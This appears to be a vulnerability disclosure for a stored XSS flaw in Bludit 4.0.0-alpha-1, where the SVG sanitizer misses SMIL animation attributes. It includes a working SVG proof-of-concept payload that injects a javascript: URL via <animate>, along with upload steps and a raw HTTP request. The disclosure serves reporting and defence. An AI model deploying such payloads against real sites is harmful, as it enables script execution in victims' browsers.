# Stored XSS via SVG upload: sanitizer misses SMIL animate and XML processing instructions


## Summary

Bludit 4.0.0-alpha-1 contains a stored cross-site scripting (XSS) vulnerability caused by an incomplete SVG sanitizer. The sanitizeSVG() function in bl-kernel/functions.php, added to fix GHSA-g9j2-xqqj-5h56, only checks for javascript: URLs in the href, action, formaction and src attributes. It does not check the to, from, values and by attributes of SMIL animation elements such as <animate> and <set>, and it does not remove XML processing instructions. An authenticated user with the Author role can upload an SVG through /admin/ajax/upload-images that uses <animate attributeName="xlink:href" to="javascript:..."> to inject a javascript: URL. The file is stored and served from the site origin, and the script runs when a victim opens the SVG and clicks the link.

## Disclosure & Acknowledgment

A security advisory reporting this vulnerability was sent to the Bludit developers on November 11, 2026, following the project's [Security Policy](https://github.com/bludit/bludit/security).

However, I have not received any response or acknowledgment of my vulnerability report.

Proof:

![Evidence](evidence/image14.png)

## Walkthrough

> Endpoint: POST /admin/ajax/upload-images.

> Preconditions: logged in. Execution is browser-dependent.



PoC Script:
```
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="320" height="120">
  <a xlink:href="https://example.com/">
    <rect x="10" y="15" width="280" height="75" rx="12" fill="#2563eb"/>
    <text x="150" y="62" text-anchor="middle" font-family="Arial" font-size="24" font-weight="bold" fill="white">CLICK HERE</text>
    <animate attributeName="xlink:href" to="javascript:alert('XSS')" begin="0s" dur="1s" fill="freeze"/>
  </a>
</svg>
```

![Image 1](evidence/image1.png)


Upload it inside content:

![Image 1](evidence/image2.png)


Click on save, to submit the changes.

![Image 1](evidence/image3.png)


Intercept the request, copy the uuid and go to : /bl-content/uploads/pages/<uuid>/test.svg


```
GET /bl-content/uploads/pages/5930e761dc017a688fc1d98dfeecfdca/test.svg HTTP/1.1
Host: 127.0.0.1:8090
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Origin: http://127.0.0.1:8090
Connection: keep-alive
Referer: http://127.0.0.1:8090/admin/edit-content/test-0
Cookie: BLUDIT-KEY=5c5e1a23320170d959c6d3377a31632e
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
```

![Image 1](evidence/image4.png)


![Image 1](evidence/image5.png)
